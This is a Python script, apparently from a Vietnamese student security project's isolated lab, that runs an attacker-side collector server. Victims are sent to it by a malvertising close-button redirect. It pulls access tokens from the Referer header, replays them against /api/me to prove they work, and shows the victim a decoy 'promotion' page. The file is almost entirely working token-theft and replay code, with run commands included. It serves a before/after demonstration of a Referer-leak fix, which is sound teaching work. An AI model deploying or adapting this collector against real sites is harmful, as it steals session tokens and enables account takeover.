"""KB3a — máy thu thập Referer phía tấn công (chạy trên Kali, docs/scenarios.md, docs/token-design.md §8).

Vai trò trong kịch bản (đổi theo góp ý GVHD tuần 9): trang bán hàng /kb3a/ bật một quảng cáo bên thứ ba;
nạn nhân bấm "×" để đóng thì trình duyệt ĐIỀU HƯỚNG sang máy này (malvertising close-button hijack). Cú
điều hướng là request cấp cao nhất nên trình duyệt gắn header Referer. Ở Before (TOKEN_IN_URL=on,
Referrer-Policy: unsafe-url) Referer mang NGUYÊN URL nạn nhân — kèm ?access_token=. Script đọc Referer,
tách token, và (tùy chọn) phát lại vào GET /api/me để CHỨNG MINH token dùng được, đồng thời trả về một
trang HTML "ưu đãi" cho nạn nhân thấy. Ở After token không lọt vào Referer nên không có gì để phát lại.
Proxy trình duyệt nạn nhân qua Burp để thấy rõ request điều hướng này và header Referer.

Chỉ dùng trong lab của đồ án (mạng cô lập, tài khoản tự tạo). Chỉ thư viện chuẩn, không cài gì thêm.

    python3 kb3a_collector.py --port 8443 --cert kali.crt --key kali.key \
            --target https://192.168.50.30 --insecure
    # rồi mở trên máy nạn nhân: https://192.168.50.30/kb3a/?access_token=<token của nạn nhân>

LƯU Ý mixed-content: trang nạn nhân là HTTPS, nên ảnh mồi cũng phải HTTPS, nếu không trình duyệt chặn
request (và không rò Referer). Dùng --cert/--key để collector chạy HTTPS; máy nạn nhân phải tin cert này
(import, hoặc trình duyệt chạy với bỏ qua lỗi cert trong lab). Không có cert thì chạy HTTP (chỉ tiện khi
mở trực tiếp bằng công cụ, không qua trang HTTPS).

Test cục bộ trên máy dev (một máy, stack Docker ở https://localhost), tái dùng cert tự ký của app:
    python3 kb3a_collector.py --port 9443 --cert deploy/nginx/certs/server.crt \
            --key deploy/nginx/certs/server.key --target https://localhost --insecure
    # mở: https://localhost/kb3a/?access_token=<token>&collector=https://127.0.0.1:9443/p.png
"""

import argparse
import ssl
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# PNG 1×1 trong suốt: giữ lại cho ai còn tải ảnh (tương thích ngược / test).
PIXEL = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4"
    "890000000d49444154789c6360000002000154a24f5f0000000049454e44ae426082"
)

# Trang HTML trả cho nạn nhân sau khi bấm × (cú điều hướng mang Referer). Trông vô hại như một landing ưu đãi.
LANDING_HTML = (
    "<!doctype html><html lang=vi><head><meta charset=utf-8>"
    "<title>Ưu đãi Mini Shop</title></head><body style='font-family:system-ui;max-width:560px;"
    "margin:60px auto;text-align:center'>"
    "<h1>🎁 Cảm ơn bạn đã quan tâm!</h1>"
    "<p>Mã ưu đãi sẽ được gửi tới bạn trong giây lát.</p>"
    "<p style='color:#888;font-size:.85rem'>(Trang trình diễn KB3a — máy thu thập của kẻ tấn công)</p>"
    "</body></html>"
).encode("utf-8")


def extract_token(referer: str) -> str | None:
    query = urllib.parse.urlsplit(referer).query
    return urllib.parse.parse_qs(query).get("access_token", [None])[0]


def replay(target: str, token: str, insecure: bool) -> str:
    """Phát lại token vào GET /api/me để chứng minh nó dùng được (Bearer, kịch bản KB3a = DPOP off)."""
    ctx = ssl._create_unverified_context() if insecure else None
    req = urllib.request.Request(f"{target}/api/me", headers={"Authorization": f"Bearer {token}"})
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            return f"GET /api/me -> {resp.status} {resp.read(400).decode('utf-8', 'replace')}"
    except urllib.error.HTTPError as exc:
        return f"GET /api/me -> {exc.code} (token không dùng được — có thể đang ở After)"
    except OSError as exc:
        return f"GET /api/me lỗi kết nối: {exc}"


class Handler(BaseHTTPRequestHandler):
    target: str = ""
    insecure: bool = False

    def do_GET(self) -> None:
        referer = self.headers.get("Referer", "")
        print(f"\n[+] {self.client_address[0]} tải {self.path}")
        print(f"    Referer: {referer or '(trống — không rò rỉ)'}")
        token = extract_token(referer)
        if token:
            masked = token[:12] + "…" + token[-6:] if len(token) > 24 else token
            print(f"    >>> LẤY ĐƯỢC access_token: {masked}")
            if self.target:
                print(f"    {replay(self.target, token, self.insecure)}")
        if self.path.split("?", 1)[0].endswith(".png"):
            body, ctype = PIXEL, "image/png"
        else:
            body, ctype = LANDING_HTML, "text/html; charset=utf-8"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args: object) -> None:  # tắt log mặc định, đã in ở trên
        pass


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB3a collector (lab đồ án).")
    parser.add_argument("--port", type=int, default=8443)
    parser.add_argument("--target", default="", help="https://<Web Server> để phát lại token; bỏ trống thì chỉ in Referer")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua kiểm cert tự ký của lab khi phát lại")
    parser.add_argument("--cert", help="cert PEM cho HTTPS (tránh mixed-content); thiếu thì chạy HTTP")
    parser.add_argument("--key", help="khóa riêng PEM đi kèm --cert")
    args = parser.parse_args(argv)

    Handler.target = args.target.rstrip("/")
    Handler.insecure = args.insecure
    server = ThreadingHTTPServer(("0.0.0.0", args.port), Handler)
    scheme = "http"
    if args.cert and args.key:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(args.cert, args.key)
        server.socket = ctx.wrap_socket(server.socket, server_side=True)
        scheme = "https"
    print(f"KB3a collector nghe ở {scheme}://0.0.0.0:{args.port}" + (f", phát lại token vào {Handler.target}" if Handler.target else ""))
    print("Ctrl+C để dừng.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nDừng.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
